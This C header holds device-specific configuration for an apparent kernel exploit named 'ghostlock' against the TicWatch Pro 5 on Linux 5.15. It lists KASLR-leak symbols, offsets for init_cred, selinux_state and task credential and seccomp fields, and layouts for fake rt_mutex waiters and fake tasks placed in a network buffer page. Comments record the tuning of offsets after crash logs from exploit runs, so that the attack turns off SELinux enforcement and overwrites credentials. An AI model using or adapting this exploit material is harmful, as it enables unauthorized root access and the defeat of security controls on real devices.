#ifndef TARGET_H
#define TARGET_H

#define BUILD_VARIANT_LABEL "ghostlock_dace"

/* Kernel address layout. */
#define KIMAGE_TEXT_BASE 0xffffffc008000000ULL
#define MTK_VADDR_BASE 0xffffffc000000000ULL
#define P0_PAGE_OFFSET 0xffffff8000000000ULL
/* dace (TicWatch Pro 5 / SW5100): DRAM base = 0x40000000.
 *  - /proc/zoneinfo: Node 0 DMA32 start_pfn=262144 => 0x40000000
 *  - XBL memory map (xbl.img): first AddMem region is "Kernel" @0x40000000
 *  - arm64_memblock_init rounds memblock_start_of_DRAM() DOWN to 1 GiB
 *    (0x40000000 is already 1 GiB-aligned) => memstart_addr = 0x40000000 */
#define P0_PHYS_OFFSET 0x40000000ULL
#define P0_KERNEL_PHYS_LOAD 0xa8000000ULL
#define QC_GKI_6_12_PHYS_LOAD 0xc7800000ULL
#define XRING_KERNEL_PHYS_LOAD 0x80200000ULL
#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffff8c00000000ULL
#define DIRECT_MAP_BASE 0xffffff8000000000ULL
#define DIRECT_MAP_END (DIRECT_MAP_BASE + (64ULL << 30))
#define VMEMMAP_START 0xfffffffe00000000ULL

/* Symbol offsets. */
#define INIT_TASK_OFF 0x0211e280ULL
#define INIT_CRED_OFF 0x02130748ULL
#define ROOT_TASK_GROUP_OFF 0x02317580ULL
/* dace: 0x02358ee0 resolves to link addr 0xffffffc00a358ee0, which matches NO
 * symbol in the 155,921-entry table -- writing there lands ~0x9AC718 past
 * selinux_state in the kernel bss, silently corrupting an unrelated variable
 * (enforce never clears, panic arrives later). 0x02D240F8 -> 0xffffffc00ad240f8
 * is exactly "T selinux_state" (and agrees with the generated offsets.h). */
#define SELINUX_ENFORCING_OFF 0x02D240F8ULL
#define SELINUX_BLOB_SIZES_OFF 0x0167b5d0ULL
#define SECURITY_HOOK_HEADS_OFF 0x00000000ULL

/* KASLR leak symbols. */
#define SLIDE_NFULNL_LOGGER_OFF 0x02112260ULL
#define SLIDE_LOGGERS_0_1_OFF 0x021121b0ULL
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x02379ed8ULL
#define SLIDE_SYSCTL_BOOTID_OFF 0x02379ed8ULL

/* Kernel addresses. */
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define INIT_CRED (KIMAGE_TEXT_BASE + INIT_CRED_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define SELINUX_BLOB_SIZES (KIMAGE_TEXT_BASE + SELINUX_BLOB_SIZES_OFF)
#define SECURITY_HOOK_HEADS (KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF)
#define SLIDE_NFULNL_LOGGER_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_LOGGERS_0_1_IMAGE (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

#define PSELECT_WAITER_WORD_SHIFT -2

/* Fake waiter and task layouts. */
#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x28
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF 0x50
#define FAKE_WAITER_LOCK_OFF 0x58
#define FAKE_WAITER_WAKE_STATE_OFF 0x60
#define FAKE_WAITER_WW_CTX_OFF 0x68

/* task_struct.usage (refcount_t, 4 bytes).
 *
 * 0x40 was the 6.6 default this block was copied from; on dace's 5.15.144 it is
 * WRONG and the error is not cosmetic.  Measured 2026-10-07 03:1x by
 * disassembling the device's own kernel image (fw/vmlinux.elf, NDK llvm-nm +
 * llvm-objdump):
 *
 *   get_task_struct @ ffffffc00813c258:
 *     ffffffc00813c268  add x8, x0, #0x38        <- &task->usage
 *     ffffffc00813c274  mov  w9, #0x1
 *     ffffffc00813c278  ldadd w9, w9, [x8]       <- refcount_inc
 *   put_task_struct @ ffffffc00813c318:
 *     ffffffc00813c328  add x8, x0, #0x38
 *     ffffffc00813c33c  ldaddl w9, w9, [x8]
 *
 * So the page image carried usage==0 (the page is zeroed at +0x38, and 0x100
 * landed on an unrelated field), and the walk's
 *     get_task_struct(waiter->task)
 * on our in-page fake task hit the refcount sanity check:
 *   "refcount_t: addition on 0; use-after-free."  -> lib/refcount.c  -> brk
 *   at rt_mutex_adjust_prio_chain+0xe88   (measured sweep-2026-10-07_030505)
 * followed by "refcount_t: underflow; use-after-free." at +0x13fc from
 * put_task_struct.  That is one of the two dominant failure classes in
 * GHOSTLOCK_PRESTEAL=2 mode and it is entirely ours.
 *
 * HackTricks' porting note says the same thing from the other side:
 * "validate every dereferenced fake field because a malformed waiter normally
 * crashes before the useful erase operation". */
#define FAKE_TASK_USAGE_OFF 0x38
#define FAKE_TASK_PRIO_OFF 0x84
#define FAKE_TASK_NORMAL_PRIO_OFF 0x8c
#define FAKE_TASK_TASK_GROUP_OFF 0x348
#define FAKE_TASK_PI_LOCK_OFF 0x90c
#define FAKE_TASK_PI_WAITERS_OFF 0x920
#define FAKE_TASK_PI_TOP_TASK_OFF 0x930
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x938

#define TASK_PID_OFF 0x618
#define TASK_TGID_OFF 0x61c
#define TASK_ATOMIC_FLAGS_OFF 0x5d8
#define TASK_REAL_CRED_OFF 0x818
#define TASK_CRED_OFF 0x820
#define TASK_COMM_OFF 0x830
#define TASK_TASKS_OFF 0x550
#define TASK_THREAD_INFO_FLAGS_OFF 0x00
#define TASK_SECCOMP_OFF 0x8e8

#define CRED_UID_OFF 8
#define CRED_SECUREBITS_OFF 40
#define CRED_CAPS_OFF 48
#define CRED_SECURITY_OFF 128
#define SELINUX_CRED_BLOB_OFF 0
#define SELINUX_CRED_OSID_OFF 0
#define SELINUX_CRED_SID_OFF 4
#define SECCOMP_MODE_OFF 0x00
#define SECCOMP_FILTER_COUNT_OFF 0x04
#define SECCOMP_FILTER_OFF 0x08
#define TIF_SECCOMP_BIT 11
#define PFA_NO_NEW_PRIVS_BIT 0

#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_SLAB_CACHE_OFF 0x18
#define STRUCT_PAGE_TYPE_OFF 0x30

#define LOCK_OFF 0x0E80
#define W0_OFF 0x1180
#define FOPS_OFF 0x0F80
#define RIGHT_OFF 0x1240
#define LEFT_OFF 0x1260
#define FAKE_TASK_OFF 0x1280

/* W2 payload. */
#define CRED_COPY_OFF 0x1080

/* SECOND, INDEPENDENT ROUTE TREE inside the same order-2 frag page.
 * A single walk is destructive to the page: rt_mutex_dequeue/enqueue rewrite
 * &lock->waiters.rb_node and rb_leftmost, and the erase consumes the entry, so
 * a second walk over the same lock trips rt_mutex_top_waiter()'s BUG_ON
 * (observed: kernel/locking/rtmutex_common.h:118, Comm: gl87).  Because this
 * device grants exactly one successful mcast route per boot, the second shot of
 * the W2+W2b style pair has to reuse this page -- so the payload lays down a
 * byte-identical lock/waiter/task triple a second time, far away from every
 * other object (all existing ones end below 0x2000; the block is 0x4000). */
#define LOCK2_OFF 0x2800
#define W02_OFF   0x2A00
#define FAKE_TASK2_OFF 0x2C00

/* TCP zerocopy payload offsets: the whole payload must fit inside one skb
 * frag page, and that page is only SKB_FRAG_SIZE (= the mm_struct slab size,
 * 16 KB on a 4-CPU SoC) rather than the 32 KB the two 0x8000 slots below
 * assumed. fake_task therefore uses the same 0x1280 slot the pselect table
 * uses (its last written field, task_seccomp at +0x860, ends at 0x1B38) and
 * the cred copy moves to 0x2000 right behind it. */
#define TCP_FAKE_TASK_OFF 0x1280
#define TCP_CRED_COPY_OFF 0x2000

#endif
